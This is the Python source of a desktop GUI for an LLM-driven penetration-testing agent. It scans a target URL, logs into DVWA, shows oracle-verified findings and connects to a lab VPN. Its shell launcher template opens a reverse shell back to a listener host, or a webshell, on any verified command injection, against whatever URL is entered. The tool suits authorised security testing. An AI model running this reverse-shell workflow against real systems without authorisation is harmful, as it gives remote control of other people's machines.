"""Desktop GUI for the LLM pentest agent (Phase 5) — stage 2 + fetch + shell + vpn + advanced.

Runs the real agent in a background thread, streams its activity live, and fills
the findings table with the oracle's verdicts. 'Fetch' pulls the provider's real
models. On a REAL command injection, 'open shell' launches an interactive shell
in a new terminal (reverse shell if LHOST is set, else webshell), reusing
exploit/reverse.py and exploit/webshell.py unchanged. 'Connect' starts OpenVPN
from a chosen .ovpn and auto-fills LHOST from tun0. The optional Guidance field
steers the agent (advanced mode); empty means simple mode. A startup preflight
check reports any missing external tools. The core is untouched.

Run:  python gui.py        (needs:  pip install pyside6)
Pressing Run makes real API calls — test with a cheap model + a spend limit.
"""

import os
import re
import sys
import time
import shutil
import tempfile
import subprocess

import requests

from PySide6.QtCore import Qt, QThread, Signal, QTimer
from PySide6.QtWidgets import (
    QApplication, QWidget, QVBoxLayout, QHBoxLayout, QLabel, QLineEdit,
    QComboBox, QPushButton, QPlainTextEdit, QFrame, QFileDialog,
)

from run import prepare_session, login_dvwa, build_goal
from agent.loop import run_agent
from oracle.oracle import classify_finding, _canonical, _clean_param
from tools.tools import _session

# Provider -> a few starter model strings (replaced by live Fetch; editable too).
MODELS_BY_PROVIDER = {
    "OpenAI (ChatGPT)": ["openai/gpt-4o", "openai/gpt-4o-mini"],
    "Anthropic (Claude)": ["anthropic/claude-opus-4-5", "anthropic/claude-sonnet-4-5", "anthropic/claude-haiku-5-5"],
    "Google (Gemini)": ["gemini/gemini-2.5-pro", "gemini/gemini-2.5-flash"],
    "Groq": ["groq/llama-3.3-70b-versatile"],
    "Local (Ollama)": ["ollama/llama3"],
    "Custom": [""],
}
# Provider -> env var LiteLLM reads for the key (None = no key needed).
ENV_KEY = {
    "OpenAI (ChatGPT)": "OPENAI_API_KEY",
    "Anthropic (Claude)": "ANTHROPIC_API_KEY",
    "Google (Gemini)": "GEMINI_API_KEY",
    "Groq": "GROQ_API_KEY",
    "Local (Ollama)": None,
    "Custom": "OPENAI_API_KEY",
}

# Launcher run in a new terminal when the user clicks "open shell". It re-auths
# (a new process has no session), then follows the same graceful degradation as
# the backend: reverse shell if LHOST is set, else webshell. Placeholders are
# filled with repr()'d values, so all literal braces below are doubled.
SHELL_LAUNCHER = '''\
import sys
sys.path.insert(0, {proj})
from run import login_dvwa, prepare_session
from exploit.webshell import webshell
from exploit.reverse import reverse_shell

url     = {url}
param   = {param}
base    = {base}
lhost   = {lhost}
lport   = {lport}
is_dvwa = {is_dvwa}
extra   = {{"Submit": "Submit"}} if is_dvwa else None

print("[*] authenticating to target ...")
try:
    if is_dvwa:
        login_dvwa(base, security="low")
    else:
        prepare_session(base)
except Exception as e:
    print("[!] auth step failed:", e)

if lhost:
    print(f"[*] trying reverse shell to {{lhost}}:{{lport}} ...")
    ok = reverse_shell(url, param, lhost, lport, extra_fields=extra)
    if not ok:
        print("\\n[*] reverse shell failed - dropping to webshell.\\n")
        webshell(url, param, extra_fields=extra)
else:
    print("[*] no LHOST set - opening webshell.")
    webshell(url, param, extra_fields=extra)

input("\\n[press Enter to close] ")
'''

QSS = """
QWidget { background: #131313; color: #f1f1f1;
          font-family: 'Inter','Segoe UI','DejaVu Sans',sans-serif; font-size: 14px; }
QLabel#k     { color: #5d5d5d; font-size: 11px; }
QLabel#brand { color: #f1f1f1; font-size: 15px; font-weight: 600; }
QLabel#mark  { background: #f1f1f1; border-radius: 3px; }
QLabel#live  { color: #9b9b9b; font-size: 12px; }
QLabel#statN { color: #f1f1f1; font-size: 27px; font-weight: 300; }
QLabel#statNdim { color: #5d5d5d; font-size: 27px; font-weight: 300; }
QLabel#statL { color: #5d5d5d; font-size: 11px; }
QLabel#sech  { color: #f1f1f1; font-size: 13px; font-weight: 600; }
QLabel#secr  { color: #9b9b9b; font-size: 12px; }

QLineEdit {
    background: transparent; border: none; border-bottom: 1px solid #282828;
    padding: 6px 0; color: #f1f1f1; font-size: 14px;
}
QLineEdit:focus { border-bottom: 1px solid #f1f1f1; }
QLineEdit#mono  { font-family: 'IBM Plex Mono','DejaVu Sans Mono',monospace; font-size: 13px; color: #d6d6d6; }

QComboBox {
    background: transparent; border: none; border-bottom: 1px solid #282828;
    padding: 6px 0; color: #f1f1f1;
}
QComboBox#mono { font-family: 'IBM Plex Mono','DejaVu Sans Mono',monospace; font-size: 13px; color: #d6d6d6; }
QComboBox:focus { border-bottom: 1px solid #f1f1f1; }
QComboBox::drop-down { subcontrol-origin: padding; subcontrol-position: center right; width: 18px; border: 0; }
QComboBox::down-arrow { width: 0; height: 0;
    border-left: 4px solid transparent; border-right: 4px solid transparent;
    border-top: 5px solid #9b9b9b; margin-right: 6px; }
QComboBox QAbstractItemView {
    background: #1b1b1b; border: 1px solid #282828; color: #f1f1f1;
    selection-background-color: #2a2a2a; outline: 0;
}

QPushButton#run {
    background: #f1f1f1; color: #111; border: 0; border-radius: 7px;
    padding: 10px 26px; font-weight: 600; font-size: 14px;
}
QPushButton#run:hover { background: #ffffff; }
QPushButton#run:disabled { background: #333; color: #777; }
QPushButton#ghost {
    background: #1a1a1a; color: #f1f1f1; border: 1px solid #3a3a3a;
    border-radius: 6px; padding: 8px 14px; font-size: 12px;
}
QPushButton#ghost:hover { border: 1px solid #5d5d5d; }
QPushButton#ghost:disabled { color: #5d5d5d; border: 1px solid #262626; }
QPushButton#shell {
    background: transparent; color: #9b9b9b; border: 0;
    border-bottom: 1px solid #3a3a3a; padding: 0 0 2px 0; font-size: 12px;
}
QPushButton#shell:hover { color: #f1f1f1; border-bottom: 1px solid #f1f1f1; }

QPlainTextEdit#console {
    background: #0f0f0f; border: 1px solid #202020; border-radius: 8px;
    font-family: 'IBM Plex Mono','DejaVu Sans Mono',monospace;
    font-size: 13px; color: #a6a6a6; padding: 10px 14px;
}
QFrame#hr { background: #202020; max-height: 1px; min-height: 1px; border: 0; }
QFrame#row { border-bottom: 1px solid #202020; }
"""


def detect_tun0() -> str:
    try:
        out = subprocess.run(["ip", "-4", "addr", "show", "tun0"],
                             capture_output=True, text=True, timeout=3).stdout
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", out)
        return m.group(1) if m else ""
    except Exception:
        return ""


def fetch_models(provider: str, key: str) -> list:
    """Ask the provider's API which models are available for this key."""
    if provider == "Local (Ollama)":
        r = requests.get("http://localhost:11434/api/tags", timeout=10)
        r.raise_for_status()
        return sorted("ollama/" + m["name"] for m in r.json().get("models", []))

    if provider in ("OpenAI (ChatGPT)", "Custom"):
        r = requests.get("https://api.openai.com/v1/models",
                         headers={"Authorization": f"Bearer {key}"}, timeout=15)
        r.raise_for_status()
        ids = [m["id"] for m in r.json().get("data", [])
               if m["id"].startswith(("gpt", "o1", "o3", "o4", "chatgpt"))]
        return sorted("openai/" + i for i in ids)

    if provider == "Groq":
        r = requests.get("https://api.groq.com/openai/v1/models",
                         headers={"Authorization": f"Bearer {key}"}, timeout=15)
        r.raise_for_status()
        return sorted("groq/" + m["id"] for m in r.json().get("data", []))

    if provider == "Anthropic (Claude)":
        r = requests.get("https://api.anthropic.com/v1/models",
                         headers={"x-api-key": key, "anthropic-version": "2023-06-01"}, timeout=15)
        r.raise_for_status()
        return sorted("anthropic/" + m["id"] for m in r.json().get("data", []))

    if provider == "Google (Gemini)":
        r = requests.get(
            f"https://generativelanguage.googleapis.com/v1beta/models?key={key}", timeout=15)
        r.raise_for_status()
        out = []
        for m in r.json().get("models", []):
            name = m.get("name", "").split("/")[-1]
            if name and "generateContent" in m.get("supportedGenerationMethods", []):
                out.append("gemini/" + name)
        return sorted(out)

    raise RuntimeError("Fetch not supported for this provider — type the model manually.")


def open_in_terminal(argv: list) -> str:
    """Launch a command (argv list) in a new terminal emulator. Returns the
    terminal used, or '' if none was found (the caller then prints a manual
    command). Used for both the shell launcher and the OpenVPN connection."""
    emulators = [
        ("x-terminal-emulator", lambda a: ["-e", *a]),
        ("qterminal", lambda a: ["-e", *a]),
        ("konsole", lambda a: ["-e", *a]),
        ("xfce4-terminal", lambda a: ["-e", " ".join(a)]),  # -e wants one string
        ("gnome-terminal", lambda a: ["--", *a]),
        ("xterm", lambda a: ["-e", *a]),
    ]
    for term, build in emulators:
        if shutil.which(term):
            subprocess.Popen([term, *build(argv)])
            return term
    return ""


class _EmitStream:
    """A stdout replacement that emits each completed line through a callback."""
    def __init__(self, emit):
        self.emit = emit
        self.buf = ""

    def write(self, s):
        self.buf += s
        while "\n" in self.buf:
            line, self.buf = self.buf.split("\n", 1)
            if line.strip():
                self.emit(line)

    def flush(self):
        pass


class FetchWorker(QThread):
    models = Signal(list)
    fail = Signal(str)

    def __init__(self, provider, key):
        super().__init__()
        self.provider, self.key = provider, key

    def run(self):
        try:
            self.models.emit(fetch_models(self.provider, self.key))
        except Exception as e:
            self.fail.emit(f"{type(e).__name__}: {e}")


class AgentWorker(QThread):
    line = Signal(str)
    finding = Signal(dict)
    done = Signal(dict)
    fail = Signal(str)

    def __init__(self, url, model, provider, key, hint):
        super().__init__()
        self.url, self.model, self.provider = url, model, provider
        self.key, self.hint = key, hint

    def run(self):
        old_stdout = sys.stdout
        try:
            env = ENV_KEY.get(self.provider)
            if env and self.key:
                os.environ[env] = self.key

            # Connect to the target. DVWA is auto-logged-in for convenient
            # testing; any other target uses the generic session.
            is_dvwa = False
            try:
                probe = _session.get(self.url, timeout=15)
                is_dvwa = "damn vulnerable web application" in probe.text.lower()
            except Exception:
                pass
            if is_dvwa:
                self.line.emit("[*] DVWA detected — logging in (security=low).")
                login_dvwa(self.url, security="low")
            else:
                prepare_session(self.url)

            extra = {"Submit": "Submit"} if is_dvwa else None
            goal = build_goal(self.url, self.hint)

            sys.stdout = _EmitStream(self.line.emit)
            result = run_agent(goal, model=self.model)
            sys.stdout = old_stdout

            real = unver = 0
            for f in result.get("findings", []):
                verdict = classify_finding(f, extra_fields=extra)
                label = verdict.get("label", "UNVERIFIED")
                if label == "REAL":
                    real += 1
                elif label == "UNVERIFIED":
                    unver += 1
                ctype = _canonical(f.get("vuln_type"))
                # Carry the raw target data the shell launcher needs.
                self.finding.emit({
                    "type": f.get("vuln_type", ctype),
                    "loc": f"{f.get('url','')} — {_clean_param(f.get('parameter',''))}",
                    "label": label,
                    "shell": label == "REAL" and ctype == "command_injection",
                    "url": f.get("url", ""),
                    "param": _clean_param(f.get("parameter", "")),
                    "base": self.url,
                    "is_dvwa": is_dvwa,
                })
            self.done.emit({"findings": len(result.get("findings", [])),
                            "real": real, "unver": unver})
        except Exception as e:
            sys.stdout = old_stdout
            self.fail.emit(f"{type(e).__name__}: {e}")


def field(label_text, widget):
    box = QVBoxLayout(); box.setSpacing(8)
    lab = QLabel(label_text); lab.setObjectName("k")
    box.addWidget(lab); box.addWidget(widget)
    return box


def hr():
    f = QFrame(); f.setObjectName("hr"); return f


class MainWindow(QWidget):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("Pentest Agent")
        self.resize(1060, 740)
        self.worker = None
        self.fworker = None
        self._vpn_timer = None
        self._vpn_tries = 0
        self.t0 = None
        self.timer = QTimer(self)
        self.timer.timeout.connect(self._tick)
        self._build()
        self._preflight()

    def _build(self):
        root = QVBoxLayout(self); root.setContentsMargins(0, 0, 0, 0); root.setSpacing(0)

        top = QHBoxLayout(); top.setContentsMargins(26, 18, 26, 18)
        mark = QLabel(); mark.setObjectName("mark"); mark.setFixedSize(16, 16)
        brand = QLabel("Pentest Agent"); brand.setObjectName("brand")
        top.addWidget(mark); top.addSpacing(10); top.addWidget(brand); top.addStretch(1)
        self.live = QLabel("idle"); self.live.setObjectName("live")
        top.addWidget(self.live)
        root.addLayout(top); root.addWidget(hr())

        # command row
        cmd = QHBoxLayout(); cmd.setContentsMargins(26, 20, 26, 18); cmd.setSpacing(32)
        self.url_in = QLineEdit(); self.url_in.setPlaceholderText("http://target-host:port")
        self.provider_in = QComboBox(); self.provider_in.addItems(MODELS_BY_PROVIDER.keys())
        self.provider_in.currentTextChanged.connect(self._on_provider)
        self.model_in = QComboBox(); self.model_in.setObjectName("mono"); self.model_in.setEditable(True)
        self.model_in.addItems(MODELS_BY_PROVIDER["OpenAI (ChatGPT)"])
        self.fetch_btn = QPushButton("Fetch"); self.fetch_btn.setObjectName("ghost")
        self.fetch_btn.clicked.connect(self._on_fetch)
        self.key_in = QLineEdit(); self.key_in.setObjectName("mono")
        self.key_in.setEchoMode(QLineEdit.Password); self.key_in.setPlaceholderText("api key")

        model_wrap = QWidget(); mh = QHBoxLayout(model_wrap)
        mh.setContentsMargins(0, 0, 0, 0); mh.setSpacing(8)
        mh.addWidget(self.model_in, 1); mh.addWidget(self.fetch_btn, 0)

        cmd.addLayout(field("Target", self.url_in), 20)
        cmd.addLayout(field("Provider", self.provider_in), 10)
        cmd.addLayout(field("Model", model_wrap), 16)
        cmd.addLayout(field("API key", self.key_in), 11)
        self.run_btn = QPushButton("Run"); self.run_btn.setObjectName("run")
        self.run_btn.clicked.connect(self._on_run)
        cmd.addWidget(self.run_btn, 0, Qt.AlignBottom)
        root.addLayout(cmd)

        # connection band
        conn = QHBoxLayout(); conn.setContentsMargins(26, 6, 26, 18); conn.setSpacing(28)
        self.ovpn_in = QLineEdit(); self.ovpn_in.setObjectName("mono")
        self.ovpn_in.setPlaceholderText("no .ovpn selected"); self.ovpn_in.setReadOnly(True)
        browse = QPushButton("Browse"); browse.setObjectName("ghost"); browse.clicked.connect(self._pick_ovpn)
        self.connect_btn = QPushButton("Connect"); self.connect_btn.setObjectName("ghost")
        self.connect_btn.clicked.connect(self._on_connect)
        self.lhost_in = QLineEdit(detect_tun0()); self.lhost_in.setObjectName("mono")
        self.lhost_in.setPlaceholderText("auto (tun0)")
        self.lport_in = QLineEdit("4444"); self.lport_in.setObjectName("mono")
        conn.addLayout(field("VPN config (.ovpn)", self.ovpn_in), 20)
        conn.addWidget(browse, 0, Qt.AlignBottom); conn.addWidget(self.connect_btn, 0, Qt.AlignBottom)
        conn.addLayout(field("LHOST (reverse shell)", self.lhost_in), 11)
        conn.addLayout(field("LPORT", self.lport_in), 6)
        root.addLayout(conn)

        # advanced guidance (optional): empty = simple mode, filled = advanced
        adv = QHBoxLayout(); adv.setContentsMargins(26, 0, 26, 16)
        self.hint_in = QLineEdit(); self.hint_in.setObjectName("mono")
        self.hint_in.setPlaceholderText(
            "optional guidance — a parameter, a link, or a vuln type to focus on")
        adv.addLayout(field("Guidance (advanced, optional)", self.hint_in), 1)
        root.addLayout(adv); root.addWidget(hr())

        # stats
        stats = QHBoxLayout(); stats.setContentsMargins(26, 18, 26, 18); stats.setSpacing(52)
        self.n_find, c1 = self._stat("0", "findings")
        self.n_real, c2 = self._stat("0", "verified real")
        self.n_unv, c3 = self._stat("0", "unverified", dim=True)
        self.n_el, c4 = self._stat("00:00", "elapsed")
        for c in (c1, c2, c3, c4):
            stats.addLayout(c)
        stats.addStretch(1)
        root.addLayout(stats); root.addWidget(hr())

        # findings
        fh = QHBoxLayout(); fh.setContentsMargins(26, 16, 26, 10)
        a = QLabel("Findings"); a.setObjectName("sech")
        b = QLabel("oracle-verified"); b.setObjectName("secr")
        fh.addWidget(a); fh.addStretch(1); fh.addWidget(b)
        root.addLayout(fh)
        self.find_box = QVBoxLayout(); self.find_box.setContentsMargins(0, 0, 0, 0); self.find_box.setSpacing(0)
        root.addLayout(self.find_box)
        self.empty = QLabel("   No findings yet — press Run.")
        self.empty.setStyleSheet("color:#5d5d5d;font-size:13px;padding:8px 26px;")
        self.find_box.addWidget(self.empty)

        # activity
        ah = QHBoxLayout(); ah.setContentsMargins(26, 16, 26, 10)
        c = QLabel("Activity"); c.setObjectName("sech")
        d = QLabel("live"); d.setObjectName("secr")
        ah.addWidget(c); ah.addStretch(1); ah.addWidget(d)
        root.addLayout(ah)
        self.console = QPlainTextEdit(); self.console.setObjectName("console"); self.console.setReadOnly(True)
        self.console.setPlaceholderText("Agent activity will stream here when you press Run…")
        wrap = QHBoxLayout(); wrap.setContentsMargins(26, 0, 26, 22); wrap.addWidget(self.console)
        root.addLayout(wrap, 1)

    def _preflight(self):
        """On startup, report which external system tools are missing (instead
        of failing cryptically mid-run). Non-blocking: the window opens either
        way. We report and suggest the install command; we never auto-install."""
        tools = {
            "openvpn": "VPN connect",
            "sqlmap": "SQL injection (agent)",
            "ffuf": "content discovery (agent)",
            "gobuster": "content discovery (agent)",
            "nmap": "scanning (agent)",
            "curl": "HTTP from the shell (agent)",
            "ip": "tun0 / LHOST detection",
        }
        missing = [t for t in tools if not shutil.which(t)]
        terms = ["x-terminal-emulator", "qterminal", "konsole",
                 "xfce4-terminal", "gnome-terminal", "xterm"]
        if not any(shutil.which(t) for t in terms):
            missing.append("a terminal emulator (e.g. xterm)")
        if not missing:
            self.console.appendPlainText("[preflight] all required system tools found.")
            return
        self.console.appendPlainText(
            "[preflight] The following tools need to be installed: " + ", ".join(missing))
        pkgs = " ".join(t for t in missing if " " not in t)
        if pkgs:
            mgr = next((c for m, c in [("apt", "sudo apt install"),
                                       ("dnf", "sudo dnf install"),
                                       ("pacman", "sudo pacman -S")] if shutil.which(m)),
                       "your package manager")
            self.console.appendPlainText(f"[preflight] install with:  {mgr} {pkgs}")

    def _stat(self, number, label, dim=False):
        box = QVBoxLayout(); box.setSpacing(5)
        n = QLabel(number); n.setObjectName("statNdim" if dim else "statN")
        l = QLabel(label); l.setObjectName("statL")
        box.addWidget(n); box.addWidget(l)
        return n, box

    def _add_finding(self, f):
        if self.empty is not None:
            self.empty.setParent(None); self.empty = None
        label = f["label"]
        row = QFrame(); row.setObjectName("row")
        h = QHBoxLayout(row); h.setContentsMargins(26, 15, 26, 15)
        left = QVBoxLayout(); left.setSpacing(4)
        name_line = QHBoxLayout(); name_line.setSpacing(12)
        name = QLabel(f["type"]); name.setStyleSheet("color:#f1f1f1;font-size:14px;font-weight:500;")
        name_line.addWidget(name)
        if f.get("shell"):
            sh = QPushButton("open shell"); sh.setObjectName("shell")
            sh.setCursor(Qt.PointingHandCursor)
            sh.clicked.connect(lambda _=False, fn=f: self._open_shell(fn))
            name_line.addWidget(sh)
        name_line.addStretch(1)
        loc = QLabel(f["loc"])
        loc.setStyleSheet("color:#9b9b9b;font-size:12px;font-family:'IBM Plex Mono','DejaVu Sans Mono',monospace;")
        left.addLayout(name_line); left.addWidget(loc)
        h.addLayout(left, 1)
        v = QLabel(label if label == "REAL" else label.lower())
        if label == "REAL":
            v.setStyleSheet("color:#f1f1f1;font-size:12px;font-weight:600;letter-spacing:1px;")
        else:
            v.setStyleSheet("color:#5d5d5d;font-size:12px;")
        h.addWidget(v, 0, Qt.AlignVCenter)
        self.find_box.addWidget(row)

    # ---- handlers ----
    def _on_provider(self, name):
        self.model_in.clear()
        self.model_in.addItems(MODELS_BY_PROVIDER.get(name, [""]))

    def _on_fetch(self):
        provider = self.provider_in.currentText()
        key = self.key_in.text().strip()
        if ENV_KEY.get(provider) and not key:
            self.console.appendPlainText("[!] Enter the API key before fetching models.")
            return
        self.fetch_btn.setEnabled(False); self.fetch_btn.setText("…")
        self.fworker = FetchWorker(provider, key)
        self.fworker.models.connect(self._on_models)
        self.fworker.fail.connect(self._on_fetch_fail)
        self.fworker.start()

    def _on_models(self, models):
        self.fetch_btn.setEnabled(True); self.fetch_btn.setText("Fetch")
        if models:
            self.model_in.clear(); self.model_in.addItems(models)
            self.model_in.showPopup()
            self.console.appendPlainText(f"[*] Loaded {len(models)} models from the provider.")
        else:
            self.console.appendPlainText("[*] Provider returned no models.")

    def _on_fetch_fail(self, msg):
        self.fetch_btn.setEnabled(True); self.fetch_btn.setText("Fetch")
        self.console.appendPlainText(f"[fetch error] {msg}")

    def _pick_ovpn(self):
        path, _ = QFileDialog.getOpenFileName(self, "Select .ovpn config", "", "OpenVPN (*.ovpn)")
        if path:
            self.ovpn_in.setText(path)

    def _on_connect(self):
        ovpn = self.ovpn_in.text().strip()
        if not ovpn:
            self.console.appendPlainText("[vpn] select an .ovpn file first (Browse).")
            return
        term = open_in_terminal(["sudo", "openvpn", "--config", ovpn])
        if not term:
            self.console.appendPlainText("[vpn] no terminal emulator found to run openvpn.")
            return
        self.console.appendPlainText(
            f"[vpn] launching OpenVPN in a new {term} window — enter your sudo password there.")
        self.console.appendPlainText("[vpn] waiting for tun0 to come up …")
        self.connect_btn.setEnabled(False); self.connect_btn.setText("…")
        self._vpn_tries = 0
        self._vpn_timer = QTimer(self)
        self._vpn_timer.timeout.connect(self._check_vpn)
        self._vpn_timer.start(2000)

    def _check_vpn(self):
        self._vpn_tries += 1
        ip = detect_tun0()
        if ip:
            self._vpn_timer.stop()
            self.lhost_in.setText(ip)
            self.connect_btn.setEnabled(True); self.connect_btn.setText("Connected")
            self.console.appendPlainText(f"[vpn] tun0 up — LHOST set to {ip}")
        elif self._vpn_tries >= 20:  # ~40s
            self._vpn_timer.stop()
            self.connect_btn.setEnabled(True); self.connect_btn.setText("Connect")
            self.console.appendPlainText(
                "[vpn] tun0 did not appear within 40s — check the OpenVPN window for errors.")

    def _open_shell(self, f):
        """Write a launcher for this verified finding and open it in a terminal:
        reverse shell if LHOST is set, else webshell (graceful degradation)."""
        lhost = self.lhost_in.text().strip()
        lport = self.lport_in.text().strip() or "4444"
        script = SHELL_LAUNCHER.format(
            proj=repr(os.path.dirname(os.path.abspath(__file__))),
            url=repr(f.get("url", "")),
            param=repr(f.get("param", "")),
            base=repr(f.get("base", "")),
            lhost=repr(lhost),
            lport=repr(lport),
            is_dvwa=repr(bool(f.get("is_dvwa"))),
        )
        fd, path = tempfile.mkstemp(prefix="shell_", suffix=".py")
        with os.fdopen(fd, "w") as fh:
            fh.write(script)

        mode = f"reverse shell → {lhost}:{lport}" if lhost else "webshell"
        term = open_in_terminal([sys.executable, path])
        if term:
            self.console.appendPlainText(f"[shell] opening {mode} in a new {term} window …")
        else:
            self.console.appendPlainText(
                "[shell] no terminal emulator found. Run it manually:\n"
                f"  {sys.executable} {path}")

    def _tick(self):
        if self.t0:
            s = int(time.time() - self.t0)
            self.n_el.setText(f"{s // 60:02d}:{s % 60:02d}")

    def _on_run(self):
        provider = self.provider_in.currentText()
        url = self.url_in.text().strip()
        model = self.model_in.currentText().strip()
        key = self.key_in.text().strip()
        hint = self.hint_in.text().strip()
        if not url:
            self.console.appendPlainText("[!] Enter a target URL first."); return
        if ENV_KEY.get(provider) and not key:
            self.console.appendPlainText("[!] Enter your API key first."); return
        if not model:
            self.console.appendPlainText("[!] Enter a model string first."); return

        self.console.clear()
        while self.find_box.count():
            w = self.find_box.takeAt(0).widget()
            if w:
                w.setParent(None)
        self.empty = None
        for lab in (self.n_find, self.n_real, self.n_unv):
            lab.setText("0")
        self.n_el.setText("00:00")
        self.run_btn.setEnabled(False)
        self.live.setText("running")
        self.t0 = time.time(); self.timer.start(1000)

        self.worker = AgentWorker(url, model, provider, key, hint)
        self.worker.line.connect(self.console.appendPlainText)
        self.worker.finding.connect(self._on_finding)
        self.worker.done.connect(self._on_done)
        self.worker.fail.connect(self._on_fail)
        self.worker.start()

    def _on_finding(self, f):
        self._add_finding(f)
        self.n_find.setText(str(int(self.n_find.text()) + 1))
        if f["label"] == "REAL":
            self.n_real.setText(str(int(self.n_real.text()) + 1))
        elif f["label"] == "UNVERIFIED":
            self.n_unv.setText(str(int(self.n_unv.text()) + 1))

    def _on_done(self, s):
        self.timer.stop()
        self.live.setText("done")
        self.run_btn.setEnabled(True)
        self.console.appendPlainText(
            f"\n[done] {s['findings']} finding(s): {s['real']} REAL, {s['unver']} UNVERIFIED")

    def _on_fail(self, msg):
        self.timer.stop()
        self.live.setText("error")
        self.run_btn.setEnabled(True)
        self.console.appendPlainText(f"\n[error] {msg}")


def main():
    app = QApplication(sys.argv)
    app.setStyleSheet(QSS)
    w = MainWindow(); w.show()
    sys.exit(app.exec())


if __name__ == "__main__":
    main()